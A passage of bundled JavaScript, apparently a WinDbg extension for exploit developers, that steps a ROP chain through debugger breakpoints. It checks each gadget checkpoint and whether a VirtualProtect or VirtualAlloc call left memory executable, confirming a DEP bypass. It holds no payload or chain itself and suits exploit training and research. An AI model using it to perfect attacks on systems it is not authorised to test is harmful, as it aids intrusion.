      events: session.events.map((event) => __spreadProps(__spreadValues({}, event), { detail: jsonSafe(event.detail, pointerSize) }))
    };
  }
  function renderProofMarkdown(record) {
    var _a, _b, _c, _d;
    const lines = [
      `# ROP proof ${record.sessionId}`,
      "",
      `- Execution status: **${record.executionStatus}**`,
      `- Objective status: **${record.objectiveStatus}** \u2014 ${record.objectiveReason}`,
      `- Session state: ${record.state}`,
      `- Target: ${record.targetPath || "unavailable"}`,
      `- File SHA-256: ${(_a = record.targetSha256) != null ? _a : "unavailable"}`,
      `- Loaded header SHA-256: ${(_b = record.targetHeaderSha256) != null ? _b : "unavailable"}`,
      "",
      "## Checkpoints",
      ""
    ];
    for (const observation2 of record.observations) {
      lines.push(`### Checkpoint ${observation2.checkpointId}: ${observation2.outcome}`, "", observation2.reason, "");
      for (const assertion of observation2.assertions) {
        const values = assertion.expectedValue === void 0 && assertion.observedValue === void 0 ? "" : ` (expected ${(_c = assertion.expectedValue) != null ? _c : "unavailable"}, observed ${(_d = assertion.observedValue) != null ? _d : "unavailable"})`;
        lines.push(`- ${assertion.subject}: **${assertion.status}**${values} \u2014 ${assertion.reason}`);
      }
      lines.push("");
    }
    lines.push("## Event log", "");
    for (const event of record.events) lines.push(`- ${event.sequence}: ${event.kind} (${event.timestamp})`);
    return `${lines.join("\n")}
`;
  }
  var ACTIVE_STATES = /* @__PURE__ */ new Set([
    "ARMED",
    "CHECKPOINT_REACHED",
    "POSTCONDITION_ARMED",
    "POSTCONDITION_OBSERVED"
  ]);
  var ProofSessionStore = class {
    constructor() {
      this.sessions = [];
      this.eventSequence = 0;
    }
    add(session) {
      if (this.active()) throw new Error("A ROP proof session is already active.");
      this.sessions.push(session);
      return session;
    }
    active() {
      const session = this.sessions[this.sessions.length - 1];
      return session && ACTIVE_STATES.has(session.state) ? session : void 0;
    }
    latest() {
      return this.sessions[this.sessions.length - 1];
    }
    history() {
      return this.sessions;
    }
    appendEvent(session, kind, detail = {}) {
      const event = {
        sequence: this.eventSequence,
        timestamp: (/* @__PURE__ */ new Date()).toISOString(),
        kind,
        detail
      };
      this.eventSequence += 1;
      session.events.push(event);
      return event;
    }
  };

  // src/rop/proof/postcondition.ts
  var SUPPORTED_ARGUMENT_COUNTS = {
    VirtualProtect: 4,
    VirtualAlloc: 4
  };
  function canonicalApi(api) {
    var _a;
    if (api === void 0) return void 0;
    const symbol = api.slice(api.lastIndexOf("!") + 1).toLowerCase();
    return (_a = Object.keys(SUPPORTED_ARGUMENT_COUNTS).find((name) => name.toLowerCase() === symbol)) != null ? _a : api;
  }
  function supportsPostcondition(api) {
    return api !== void 0 && SUPPORTED_ARGUMENT_COUNTS[api] !== void 0;
  }
  var DWORD_LIMIT = BigInt(4294967296);
  function uint32le(bytes, offset = 0) {
    return BigInt(bytes[offset]) | BigInt(bytes[offset + 1]) << BigInt(8) | BigInt(bytes[offset + 2]) << BigInt(16) | BigInt(bytes[offset + 3]) << BigInt(24);
  }
  function wordLe(bytes) {
    return bytes.reduce((value, byte, index) => value | BigInt(byte) << BigInt(index * 8), BigInt(0));
  }
  function register(snapshot, name) {
    const normalized = name.toLowerCase();
    if (normalized === "eip" || normalized === "rip") return snapshot.eip;
    if (normalized === "esp" || normalized === "rsp") return snapshot.esp;
    return snapshot.registers[normalized];
  }
  function captureStdcallFrame(api, esp, adapter) {
    const argumentCount = SUPPORTED_ARGUMENT_COUNTS[api];
    if (argumentCount === void 0) {
      return { status: "UNVERIFIED", api, esp, arguments: [], rawBytes: new Uint8Array(), reason: `unsupported API ${api}` };
    }
    const registers = adapter.readRegisters();
    if (registers.pointerSize === 8) {
      const arguments64 = ["rcx", "rdx", "r8", "r9"].map((name) => register(registers, name));
      if (arguments64.some((value) => value === void 0)) {
        return { status: "UNVERIFIED", api, esp, arguments: [], rawBytes: new Uint8Array(), reason: "x64 API argument registers are unavailable" };
      }
      const read2 = adapter.readMemory(esp, 40);
      if (!read2.ok || read2.value.length !== 40) {
        return { status: "UNVERIFIED", api, esp, arguments: [], rawBytes: read2.ok ? read2.value : new Uint8Array(), reason: read2.ok ? `runtime frame read returned ${read2.value.length} of 40 bytes` : read2.error.message };
      }
      return { status: "VERIFIED", api, esp, returnAddress: wordLe(read2.value.slice(0, 8)), arguments: arguments64, rawBytes: read2.value, reason: "runtime x64 API frame and argument registers captured" };
    }
    const length = (argumentCount + 1) * 4;
    const read = adapter.readMemory(esp, length);
    if (!read.ok || read.value.length !== length) {
      return {
        status: "UNVERIFIED",
        api,
        esp,
        arguments: [],
        rawBytes: read.ok ? read.value : new Uint8Array(),
        reason: read.ok ? `runtime frame read returned ${read.value.length} of ${length} bytes` : read.error.message
      };
    }
    const values = [];
    for (let offset = 0; offset < length; offset += 4) values.push(uint32le(read.value, offset));
    return {
      status: "VERIFIED",
      api,
      esp,
      returnAddress: values[0],
      arguments: values.slice(1),
      rawBytes: read.value,
      reason: "runtime stdcall frame captured"
    };
  }
  function evaluatePostcondition(request, frame, returnObservation, adapter) {
    const baseResult = {
      status: "UNVERIFIED",
      api: request.api,
      returnAddress: frame.returnAddress,
      protections: [],
      reason: "postcondition could not be evaluated"
    };
    if (frame.status !== "VERIFIED" || frame.api !== request.api || frame.returnAddress === void 0) {
      return __spreadProps(__spreadValues({}, baseResult), { reason: frame.reason });
    }
    if (returnObservation.eip !== frame.returnAddress) {
      return __spreadProps(__spreadValues({}, baseResult), { status: "FAILED", reason: "execution stopped somewhere other than the captured API return address" });
    }
    if (request.api !== "VirtualProtect" && request.api !== "VirtualAlloc") {
      return __spreadProps(__spreadValues({}, baseResult), { reason: `unsupported API ${request.api}` });
    }
    if (frame.arguments.length < 4) return __spreadProps(__spreadValues({}, baseResult), { reason: "runtime frame is incomplete" });
    const returnRegister = returnObservation.pointerSize === 8 ? "rax" : "eax";
    const returnValue = register(returnObservation, returnRegister);
    if (returnValue === void 0) return __spreadProps(__spreadValues({}, baseResult), { reason: `${returnRegister.toUpperCase()} return value is unavailable` });
    if (returnValue === BigInt(0)) {
      return __spreadProps(__spreadValues({}, baseResult), { status: "FAILED", returnValue, reason: `${request.api} returned failure` });
    }
    const rangeBase = request.api === "VirtualAlloc" ? returnValue : frame.arguments[0];
    const rangeSize = frame.arguments[1];
    if (rangeSize === BigInt(0)) {
      return __spreadProps(__spreadValues({}, baseResult), { status: "FAILED", returnValue, rangeBase, rangeSize, reason: "protected range has zero size" });
    }
    const rangeEnd = rangeBase + rangeSize;
    const limit = returnObservation.pointerSize === 8 ? BigInt(1) << BigInt(64) : DWORD_LIMIT;
    if (rangeBase >= limit || rangeEnd > limit || rangeEnd <= rangeBase) {
      return __spreadProps(__spreadValues({}, baseResult), { status: "FAILED", returnValue, rangeBase, rangeSize, reason: "protected range overflows target address space" });
    }
    const protections = [];
    let cursor = rangeBase;
    while (cursor < rangeEnd) {
      const queried = adapter.queryProtection(cursor);
      if (!queried.ok) {
        return __spreadProps(__spreadValues({}, baseResult), { returnValue, rangeBase, rangeSize, protections, reason: queried.error.message });
      }
      const region = queried.value;
      const regionEnd = region.base + region.size;
      if (region.size <= BigInt(0) || region.base > cursor || regionEnd <= cursor) {
        return __spreadProps(__spreadValues({}, baseResult), { returnValue, rangeBase, rangeSize, protections, reason: "protection query did not advance range coverage" });
      }
      protections.push({ address: cursor, region });
      if (!region.executable) {
        return __spreadProps(__spreadValues({}, baseResult), { status: "FAILED", returnValue, rangeBase, rangeSize, protections, reason: "runtime range is not fully executable" });
      }
      cursor = regionEnd < rangeEnd ? regionEnd : rangeEnd;
    }
    return {
      status: "VERIFIED",
      api: request.api,
      returnAddress: frame.returnAddress,
      returnValue,
      rangeBase,
      rangeSize,
      protections,
      reason: `${request.api} succeeded and the runtime range is executable`
    };
  }

  // src/rop/proof/session.ts
  var MARKER_PREFIX = "osed-proof:";
  var MARKER_V1 = /^osed-proof:v1:([A-Za-z0-9-]+):([A-Za-z0-9-]+):(\d+)$/;
  var MARKER_ANY_VERSION = /^osed-proof:v([^:]+):/;
  var sessionCounter = 0;
  function fingerprintScope(plan) {
    const gadgetAddresses = plan.checkpoints.flatMap((checkpoint) => checkpoint.provenance.flatMap((entry) => entry.address === void 0 ? [] : [entry.address]));
    const moduleNames = plan.checkpoints.flatMap((checkpoint) => checkpoint.provenance.flatMap((entry) => entry.module === void 0 ? [] : [entry.module]));
    return {
      moduleNames: [...new Set(moduleNames)],
      gadgetAddresses: [...new Set(gadgetAddresses)],
      protectionAddresses: []
    };
  }
  function ownedFrom(snapshot) {
    return {
      id: snapshot.id,
      address: snapshot.address,
      enabled: snapshot.enabled,
      oneShot: snapshot.oneShot,
      marker: snapshot.marker
    };
  }
  var ProofSessionMachine = class {
    constructor(adapter, store) {
      this.adapter = adapter;
      this.store = store;
      this.priorRegisters = /* @__PURE__ */ new Map();
      this.resolvedTargets = /* @__PURE__ */ new Map();
    }
    start(input) {
      var _a, _b;
      if (this.store.active()) throw new Error("A ROP proof session is already active.");
      const orphans = this.markerBreakpoints().filter((entry) => MARKER_V1.test(entry.marker));
      if (orphans.length > 0) {
        throw new Error(`Found ${orphans.length} orphaned rop.prove breakpoint(s). Run rop.prove("cancel", true).`);
      }
      const baselineFingerprint = captureProofFingerprint(fingerprintScope(input.plan), this.adapter);
      if (baselineFingerprint.architecture !== "x86" && baselineFingerprint.architecture !== "x64") {
        throw new Error("rop.prove requires an x86 or x64 target.");
      }
      if (baselineFingerprint.pointerSize !== (baselineFingerprint.architecture === "x64" ? 8 : 4)) {
        throw new Error("Proof target architecture and pointer size disagree.");
      }
      if (input.plan.pointerSize !== void 0 && input.plan.pointerSize !== baselineFingerprint.pointerSize) {
        throw new Error("Proof plan pointer size does not match the target.");
      }
      if (input.plan.checkpoints.length === 0) throw new Error("The proof plan has no checkpoints.");
      const current = this.adapter.readRegisters();
      if (current.pointerSize !== void 0 && current.pointerSize !== baselineFingerprint.pointerSize) {
        throw new Error("Proof register width does not match the target.");
      }
      sessionCounter += 1;
      const sessionId = (_a = input.sessionId) != null ? _a : `proof-${Date.now().toString(36)}-${sessionCounter}`;
      const nonce = (_b = input.nonce) != null ? _b : `${Date.now().toString(36)}-${sessionCounter}`;
      const session = {
        id: sessionId,
        mode: input.mode,
        state: "CHECKPOINT_REACHED",
        plan: input.plan,
        checkpointIndex: 0,
        baselineFingerprint,
        observations: [],
        events: [],
        executionStatus: "UNVERIFIED",
        objectiveStatus: "UNVERIFIED",
        objectiveReason: "not requested",
        postconditionRequested: input.postcondition === true
      };
      this.store.add(session);
      this.store.appendEvent(session, "session-started", { mode: input.mode, nonce });
      this.priorRegisters.set(session.id, current);
      const first = input.plan.checkpoints[0];
      const target = resolveProofExpression(first.target, current, current, this.adapter, baselineFingerprint.pointerSize);
      if (target.ok && target.value === current.eip) {
        const observation2 = compareCheckpoint({ checkpoint: first, previous: current, resolvedTarget: target.value, pointerSize: baselineFingerprint.pointerSize }, this.adapter);
        session.observations.push(observation2);
        session.checkpointIndex = 1;
        this.store.appendEvent(session, "checkpoint-observed", { checkpointId: first.id, outcome: observation2.outcome });
        if (observation2.outcome === "FAILED") {
          session.state = "FAILED";
          session.executionStatus = "FAILED";
          return session;
        }
      }
      return this.armOrComplete(session, nonce);
    }
    observeAndAdvance() {
      var _a, _b;
      const session = this.store.active();
      if (!session) throw new Error('No active proof session. Start one with rop.prove("guided").');
      if (session.state === "POSTCONDITION_ARMED") return this.observePostcondition(session);
      if (session.checkpointIndex >= session.plan.checkpoints.length) return this.complete(session);
      const currentFingerprint = captureProofFingerprint(fingerprintScope(session.plan), this.adapter);
      const fingerprint = compareProofFingerprint(session.baselineFingerprint, currentFingerprint, {
        ownedBreakpoint: session.ownedBreakpoint
      });
      if (fingerprint.status === "STALE_TARGET") {
        session.state = "STALE_TARGET";
        session.executionStatus = "UNVERIFIED";
        this.store.appendEvent(session, "stale-target", { reasons: fingerprint.reasons });
        return session;
      }
      const checkpoint = session.plan.checkpoints[session.checkpointIndex];
      const previous = (_a = this.priorRegisters.get(session.id)) != null ? _a : this.adapter.readRegisters();
      const targetKey = `${session.id}:${checkpoint.id}`;
      const capturedTarget = this.resolvedTargets.get(targetKey);
      const target = capturedTarget === void 0 ? resolveProofExpression(checkpoint.target, previous, previous, this.adapter, session.baselineFingerprint.pointerSize) : { ok: true, value: capturedTarget };
      const observation2 = compareCheckpoint({
        checkpoint,
        previous,
        resolvedTarget: target.ok ? target.value : void 0,
        pointerSize: session.baselineFingerprint.pointerSize
      }, this.adapter);
      session.observations.push(observation2);
      this.store.appendEvent(session, "checkpoint-observed", {
        checkpointId: checkpoint.id,
        outcome: observation2.outcome,
        exceptionCode: (_b = observation2.registers.exceptionCode) == null ? void 0 : _b.toString(16)
      });
      if (observation2.outcome === "UNEXPECTED_STOP") {
        session.state = "ARMED";
        return session;
      }
      if (session.ownedBreakpoint) {
        const deleted = this.adapter.deleteOwned(session.ownedBreakpoint);
        this.store.appendEvent(session, "breakpoint-consumed", { status: deleted.status, id: session.ownedBreakpoint.id });
        if (deleted.status === "identity-mismatch") {
          session.state = "UNVERIFIED";
          session.executionStatus = "UNVERIFIED";
          return session;
        }
        session.ownedBreakpoint = void 0;
      }
      if (observation2.outcome === "FAILED") {
        session.state = "FAILED";
        session.executionStatus = "FAILED";
        return session;
      }
      if (observation2.outcome === "UNVERIFIED") session.executionStatus = "UNVERIFIED";
      session.state = "CHECKPOINT_REACHED";
      session.checkpointIndex += 1;
      this.priorRegisters.set(session.id, observation2.registers);
      const nonce = this.sessionNonce(session);
      return this.armOrComplete(session, nonce);
    }
    status() {
      return this.store.latest();
    }
    cancel() {
      const session = this.store.active();
      if (!session) return this.store.latest();
      if (session.ownedBreakpoint) {
        const result3 = this.adapter.deleteOwned(session.ownedBreakpoint);
        this.store.appendEvent(session, "breakpoint-cancelled", { id: session.ownedBreakpoint.id, status: result3.status });
        if (result3.status === "identity-mismatch") return session;
        session.ownedBreakpoint = void 0;
      }
      session.state = "CANCELLED";
      this.store.appendEvent(session, "session-cancelled");
      return session;
    }
    cancelOrphans() {
      const results = [];
      for (const breakpoint of this.markerBreakpoints()) {
        const version = MARKER_ANY_VERSION.exec(breakpoint.marker);
        if (!version) continue;
        if (!MARKER_V1.test(breakpoint.marker)) {
          results.push({ status: "unsupported-marker-version", breakpoint });
          continue;
        }
        results.push(this.adapter.deleteOwned(ownedFrom(breakpoint)));
      }
      return results;
    }
    armOrComplete(session, nonce) {
      var _a;
      if (session.checkpointIndex >= session.plan.checkpoints.length) return this.complete(session);
      const checkpoint = session.plan.checkpoints[session.checkpointIndex];
      const previous = (_a = this.priorRegisters.get(session.id)) != null ? _a : this.adapter.readRegisters();
      const resolved = resolveProofExpression(checkpoint.target, previous, previous, this.adapter, session.baselineFingerprint.pointerSize);
      if (!resolved.ok) {
        session.state = "UNVERIFIED";
        session.executionStatus = "UNVERIFIED";
        this.store.appendEvent(session, "dynamic-target-unresolved", { checkpointId: checkpoint.id, reason: resolved.reason });
        return session;
      }
      if (checkpoint.dynamic) {
        this.store.appendEvent(session, "dynamic-target-resolved", {
          checkpointId: checkpoint.id,
          target: `0x${resolved.value.toString(16)}`
        });
      }
      this.resolvedTargets.set(`${session.id}:${checkpoint.id}`, resolved.value);
      if (session.mode === "observe") {
        session.state = "ARMED";
        return session;
      }
      const marker = `${MARKER_PREFIX}v1:${session.id}:${nonce}:${checkpoint.id}`;
      const armed = this.adapter.setOneShot(resolved.value, marker);
      if (!armed.ok) {
        session.state = "UNVERIFIED";
        this.store.appendEvent(session, "breakpoint-arm-failed", { reason: armed.error.message });
        return session;
      }
      session.ownedBreakpoint = armed.value;
      session.state = "ARMED";
      this.store.appendEvent(session, "breakpoint-armed", { id: armed.value.id, address: `0x${armed.value.address.toString(16)}` });
      return session;
    }
    complete(session) {
      const incomplete = !session.baselineFingerprint.complete || session.plan.incompleteReasons.length > 0 || session.observations.some((observation2) => observation2.outcome === "UNVERIFIED");
      session.executionStatus = incomplete ? "UNVERIFIED" : "VERIFIED";
      this.store.appendEvent(session, "execution-complete", { executionStatus: session.executionStatus });
      if (session.postconditionRequested && session.plan.api) {
        const current = this.adapter.readRegisters();
        const frame = captureStdcallFrame(session.plan.api, current.esp, this.adapter);
        session.runtimeFrame = frame;
        session.objectiveReason = frame.reason;
        if (frame.status !== "VERIFIED" || frame.returnAddress === void 0) {
          session.state = "EXECUTION_COMPLETE";
          return session;
        }
        const marker = `${MARKER_PREFIX}v1:${session.id}:${this.sessionNonce(session)}:${session.plan.checkpoints.length}`;
        if (session.mode === "guided") {
          const armed = this.adapter.setOneShot(frame.returnAddress, marker);
          if (!armed.ok) {
            session.state = "EXECUTION_COMPLETE";
            session.objectiveReason = armed.error.message;
            return session;
          }
          session.ownedBreakpoint = armed.value;
          this.store.appendEvent(session, "postcondition-breakpoint-armed", {
            id: armed.value.id,
            address: `0x${armed.value.address.toString(16)}`
          });
        }
        session.state = "POSTCONDITION_ARMED";
        return session;
      }
      session.state = "EXECUTION_COMPLETE";
      return session;
    }
    observePostcondition(session) {
      const frame = session.runtimeFrame;
      if (!frame || !session.plan.api) {
        session.state = "POSTCONDITION_FAILED";
        session.objectiveStatus = "UNVERIFIED";
        session.objectiveReason = "captured runtime frame is unavailable";
        return session;
      }
      const registers = this.adapter.readRegisters();
      if (frame.returnAddress !== registers.eip) {
        this.store.appendEvent(session, "postcondition-unexpected-stop", {
          expected: frame.returnAddress === void 0 ? void 0 : `0x${frame.returnAddress.toString(16)}`,
          observed: `0x${registers.eip.toString(16)}`
        });
        return session;
      }
      if (session.ownedBreakpoint) {
        const deleted = this.adapter.deleteOwned(session.ownedBreakpoint);
        this.store.appendEvent(session, "postcondition-breakpoint-consumed", { status: deleted.status });
        if (deleted.status === "identity-mismatch") return session;
        session.ownedBreakpoint = void 0;
      }
      const objective = evaluatePostcondition({ api: session.plan.api }, frame, registers, this.adapter);
      session.objectiveObservation = objective;
      session.objectiveStatus = objective.status;
      session.objectiveReason = objective.reason;
      session.state = objective.status === "VERIFIED" ? "POSTCONDITION_OBSERVED" : "POSTCONDITION_FAILED";
      this.store.appendEvent(session, "postcondition-observed", { status: objective.status, reason: objective.reason });
      return session;
    }
    markerBreakpoints() {
      const listed = this.adapter.listBreakpoints();
      if (!listed.ok) return [];
      return listed.value.filter((entry) => entry.marker.startsWith(MARKER_PREFIX));
    }
    sessionNonce(session) {
      const start = session.events.find((event) => event.kind === "session-started");
      return typeof (start == null ? void 0 : start.detail.nonce) === "string" ? start.detail.nonce : "session";
    }
  };

  // src/rop/proof/controller.ts
  var ProofController = class {
    constructor(dependencies) {
      this.dependencies = dependencies;
      this.machine = new ProofSessionMachine(dependencies.adapter, dependencies.store);
    }
    execute(options) {
      var _a, _b, _c, _d, _e, _f, _g;
      try {
        if (options === void 0) {
          if (!this.dependencies.store.active()) {
            return { success: false, error: 'No active proof session. Start one with rop.prove("guided").' };
          }
          return this.outcome(this.machine.observeAndAdvance());
        }
        if (options.action === "status") {
          const session2 = this.machine.status();
          return session2 ? this.outcome(session2) : { success: false, error: "No proof session has been recorded." };
        }
        if (options.action === "history") {
          return { success: true, history: this.dependencies.store.history() };
        }
        if (options.action === "cancel") {
          const session2 = this.machine.cancel();
          const orphanResults = options.orphans ? this.machine.cancelOrphans() : void 0;
          return { success: false, session: session2, orphanResults };
        }
        if (options.action === "export") {
          const session2 = this.dependencies.store.latest();
          if (!session2) return { success: false, error: "No proof session has been recorded." };
          if (!options.path) return { success: false, error: "Proof export requires an explicit path." };
          const record = serializeProofRecord(session2);
          const markdown = options.format === "markdown" || /\.md$/i.test(options.path);
          const content = markdown ? renderProofMarkdown(record) : `${JSON.stringify(record, null, 2)}
`;
          if (!this.dependencies.writeText) return { success: false, error: "Proof export is unavailable in this host." };
          this.dependencies.writeText(options.path, content);
          return {
            success: session2.executionStatus === "VERIFIED" && session2.objectiveStatus === "VERIFIED",
            session: session2,
            exportedPath: options.path,
            content
          };
        }
        if (this.dependencies.store.active()) {
          return { success: false, error: "A ROP proof session is already active; inspect status or cancel it first." };
        }
        const inherited = this.dependencies.getDefaultInput();
        const chain = (_a = options.chain) != null ? _a : inherited == null ? void 0 : inherited.chain;
        if (chain === void 0) {
          return { success: false, error: 'No chain to prove. Run rop.generate first or pass one: rop.prove("guided", "<chain>").' };
        }
        const input = {
          chain,
          corpus: (_d = (_c = (_b = this.dependencies).getCorpus) == null ? void 0 : _c.call(_b)) != null ? _d : inherited == null ? void 0 : inherited.corpus,
          // A supplied chain is unrelated to the API of the last generated one.
          api: canonicalApi((_e = options.api) != null ? _e : options.chain === void 0 ? inherited == null ? void 0 : inherited.api : void 0)
        };
        const plan = buildProofPlan(input, this.dependencies.adapter);
        if (plan.checkpoints.length === 0) {
          return { success: false, error: "No chain word matches a known gadget. Run rop.scan_live on the gadget module first." };
        }
        if (options.postcondition === true) {
          if (!supportsPostcondition(input.api)) {
            return { success: false, error: `The DEP check supports VirtualProtect and VirtualAlloc, not ${(_f = input.api) != null ? _f : "an unspecified API"}.` };
          }
          if (!plan.checkpoints[plan.checkpoints.length - 1].apiEntry) {
            return { success: false, error: "The DEP check needs a chain that ends at the IAT dispatch (a load through the slot, then jmp to that register). Leave out the words after the dispatch gadget." };
          }
        }
        const session = this.machine.start({
          mode: (_g = options.mode) != null ? _g : "guided",
          plan,
          postcondition: options.postcondition === true
        });
        return this.outcome(session);
      } catch (error2) {
        return { success: false, error: error2 instanceof Error ? error2.message : String(error2) };
      }
    }
    outcome(session) {
      return {
        success: session.executionStatus === "VERIFIED" && session.objectiveStatus === "VERIFIED",
        session
      };
    }
  };

  // src/rop/proof/windbg_adapter.ts
  function ok(value) {
    return { ok: true, value };
  }
  function fail(code, message) {
    return { ok: false, error: { code, message } };
  }
  function bigintValue(value) {
    var _a, _b;
    try {
      if (typeof value === "bigint") return value;
      if (typeof value === "number") return BigInt(value);
      if (typeof value === "string") {
        const raw = value.trim();
        if (/^0x[0-9a-f]+$/i.test(raw)) return BigInt(raw);
        if (/^[0-9a-f`]+$/i.test(raw) && (raw.includes("`") || /[a-f]/i.test(raw) || raw.length >= 8)) {
          return BigInt(`0x${raw.replace(/`/g, "")}`);
        }
        return BigInt(raw);
      }
      if (value && typeof value === "object") {
        const record = value;
        return bigintValue((_b = (_a = record.value) != null ? _a : record.Value) != null ? _b : String(value));
      }
    } catch (e) {
    }
    return void 0;
  }
  function isAllowedProofCommand(command2) {
    const trimmed = command2.trim();
    return trimmed === "bl" || /^r(?:\s+@[a-z][a-z0-9]*)+$/i.test(trimmed) || /^u\s+0x[0-9a-f]+\s+L[1-9][0-9]*$/i.test(trimmed) || /^!vprot\s+0x[0-9a-f]+$/i.test(trimmed) || /^bp\s+\/1\s+0x[0-9a-f]+\s+"\.echo\s+osed-proof:v1:[A-Za-z0-9-]+:[A-Za-z0-9-]+:\d+"$/i.test(trimmed) || /^bc\s+\d+$/i.test(trimmed);
  }
  function command(commandText) {
    if (!isAllowedProofCommand(commandText)) throw new Error(`Proof adapter rejected debugger command: ${commandText}`);
    return executeDebuggerCommand(commandText);
  }
  function iterable(value) {
    if (Array.isArray(value)) return value;
    try {
      return value ? Array.from(value) : [];
    } catch (e) {
      return [];
    }
  }
  function parseBreakpointList(lines) {
    const entries = [];
    for (const line of lines) {
      if (/^\s*\d+\s+[a-z]/i.test(line)) entries.push(line);
      else if (entries.length > 0) entries[entries.length - 1] += ` ${line.trim()}`;
    }
    return entries.flatMap((entry) => {
      var _a, _b;
      const marker = (_a = /(osed-proof:v[^\s";]+)/i.exec(entry)) == null ? void 0 : _a[1];
      const head = /^\s*(\d+)\s+([a-z])/i.exec(entry);
      const address = (_b = /\s([0-9a-f]{8}`[0-9a-f]{8}|[0-9a-f]{16}|[0-9a-f]{8})(?=\s|$)/i.exec(entry)) == null ? void 0 : _b[1];
      if (!marker || !head || !address) return [];
      return [{
        id: Number(head[1]),
        address: BigInt(`0x${address.replace(/`/g, "")}`),
        enabled: head[2].toLowerCase() !== "d",
        oneShot: true,
        // Proof markers are only ever attached to `bp /1`.
        marker,
        command: entry
      }];
    });
  }
  function hashFile(path) {
    var _a, _b, _c, _d, _e, _f, _g;
    try {
      const hostAny = host;
      const fs = (_c = (_b = (_a = hostAny.namespace) == null ? void 0 : _a.Debugger) == null ? void 0 : _b.Utility) == null ? void 0 : _c.FileSystem;
      const raw = (_f = (_d = fs == null ? void 0 : fs.OpenFile) == null ? void 0 : _d.call(fs, path)) != null ? _f : (_e = fs == null ? void 0 : fs.CreateFile) == null ? void 0 : _e.call(fs, path, "OpenExisting");
      if (!raw) return void 0;
      const file = raw;
      if (typeof file.ReadBytes !== "function") return void 0;
      const digest = new Sha256();
      for (; ; ) {
        const chunk = Uint8Array.from(iterable(file.ReadBytes(64 * 1024)).map(Number));
        if (chunk.length === 0) break;
        digest.update(chunk);
        if (chunk.length < 64 * 1024) break;
      }
      (_g = file.Close) == null ? void 0 : _g.call(file);
      return digest.digestHex();
    } catch (e) {
      return void 0;
    }
  }
  function hashLoadedHeaders(base) {
    try {
      const headers = readMemory(base, 4096);
      return headers.length === 4096 && headers[0] === 77 && headers[1] === 90 ? sha256(headers) : void 0;
    } catch (e) {
      return void 0;
    }
  }
  var WinDbgProofAdapter = class {
    readRegisters() {
      var _a, _b, _c, _d;
      const pointerSize = getPointerSize();
      const hostAny = host;
      const thread = (_a = hostAny.currentThread) != null ? _a : {};
      const registers = (_c = (_b = thread.Registers) == null ? void 0 : _b.User) != null ? _c : {};
      const parsed = {};
      const names = pointerSize === 8 ? ["rip", "rsp", "rax", "rbx", "rcx", "rdx", "rsi", "rdi", "rbp", "r8", "r9", "r10", "r11", "r12", "r13", "r14", "r15"] : ["eip", "esp", "eax", "ebx", "ecx", "edx", "esi", "edi", "ebp"];
      for (const name of names) {
        const value = bigintValue((_d = registers[name]) != null ? _d : registers[name.toUpperCase()]);
        if (value !== void 0) parsed[name] = BigInt.asUintN(pointerSize * 8, value);
      }
      const ip = pointerSize === 8 ? parsed.rip : parsed.eip;
      const sp = pointerSize === 8 ? parsed.rsp : parsed.esp;
      if (ip === void 0 || sp === void 0) throw new Error(`Unable to read ${pointerSize === 8 ? "RIP/RSP" : "EIP/ESP"} from the current thread.`);
      return { eip: ip, esp: sp, registers: parsed, pointerSize };
    }
    readMemory(address, length) {
      try {
        return ok(readMemory(address, length));
      } catch (error2) {
        return fail("memory-unreadable", error2 instanceof Error ? error2.message : String(error2));
      }
    }
    listBreakpoints() {
      try {
        return ok(parseBreakpointList(command("bl")));
      } catch (error2) {
        return fail("breakpoint-list-failed", error2 instanceof Error ? error2.message : String(error2));
      }
    }
    setOneShot(address, marker) {
      if (!/^osed-proof:v1:[A-Za-z0-9-]+:[A-Za-z0-9-]+:\d+$/.test(marker)) return fail("invalid-marker", "Invalid proof breakpoint marker.");
      try {
        command(`bp /1 0x${address.toString(16)} ".echo ${marker}"`);
        const listed = this.listBreakpoints();
        if (!listed.ok) return listed;
        const found = listed.value.find((entry) => entry.address === address && entry.marker === marker);
        return found ? ok({ id: found.id, address, enabled: found.enabled, oneShot: found.oneShot, marker }) : fail("breakpoint-unconfirmed", `The breakpoint at 0x${address.toString(16)} was requested but not recognized in bl output, so it may still be set. bl printed: ${command("bl").map((line) => line.trim()).filter(Boolean).join(" | ") || "nothing"}`);
      } catch (error2) {
        return fail("breakpoint-set-failed", error2 instanceof Error ? error2.message : String(error2));
      }
    }
    deleteOwned(breakpoint) {
      const listed = this.listBreakpoints();
      if (!listed.ok) return { status: "not-found", breakpoint };
      const observed = listed.value.find((entry) => entry.id === breakpoint.id);
      if (!observed) return this.readRegisters().eip === breakpoint.address ? { status: "already-fired", breakpoint } : { status: "not-found", breakpoint };
      if (observed.address !== breakpoint.address || observed.marker !== breakpoint.marker || observed.enabled !== breakpoint.enabled || observed.oneShot !== breakpoint.oneShot) {
        return { status: "identity-mismatch", breakpoint, observed };
      }
      command(`bc ${breakpoint.id}`);
      return { status: "deleted", breakpoint };
    }
    disassemble(address, maxInstructions) {
      try {
        const lines = command(`u 0x${address.toString(16)} L${Math.max(1, Math.floor(maxInstructions))}`);
        const instructions = lines.map((line) => {
          var _a, _b;
          return (_b = (_a = /^\s*[0-9a-f`]+\s+[0-9a-f]+\s+(.+)$/i.exec(line)) == null ? void 0 : _a[1]) == null ? void 0 : _b.trim();
        }).filter((line) => Boolean(line));
        const bytes = readMemory(address, Math.max(1, Math.min(16, maxInstructions * 4)));
        return ok({ address, bytes, instructions });
      } catch (error2) {
        return fail("disassembly-unavailable", error2 instanceof Error ? error2.message : String(error2));
      }
    }
    getFingerprint(scope) {
      var _a, _b, _c, _d, _e, _f, _g, _h;
      try {
        const hostAny = host;
        const process = (_a = hostAny.currentProcess) != null ? _a : {};
        const thread = (_b = hostAny.currentThread) != null ? _b : {};
        const rawModules = iterable(process.Modules);
        const allModules = rawModules.map((item) => {
          var _a2, _b2, _c2, _d2, _e2, _f2;
          const module = item;
          const base = (_a2 = bigintValue(module.BaseAddress)) != null ? _a2 : BigInt(0);
          const end = (_b2 = bigintValue(module.EndAddress)) != null ? _b2 : base;
          return {
            name: String((_c2 = module.Name) != null ? _c2 : ""),
            path: String((_e2 = (_d2 = module.Path) != null ? _d2 : module.Name) != null ? _e2 : ""),
            base,
            preferredBase: (_f2 = bigintValue(module.PreferredBaseAddress)) != null ? _f2 : base,
            size: end - base,
            timestamp: module.TimeDateStamp === void 0 ? void 0 : Number(module.TimeDateStamp),
            checksum: module.CheckSum === void 0 ? void 0 : Number(module.CheckSum)
          };
        });
        const target = scope.targetPath ? allModules.find((module) => module.path.toLowerCase() === scope.targetPath.toLowerCase()) : allModules[0];
        const selectedNames = new Set(scope.moduleNames.map((name) => name.toLowerCase()));
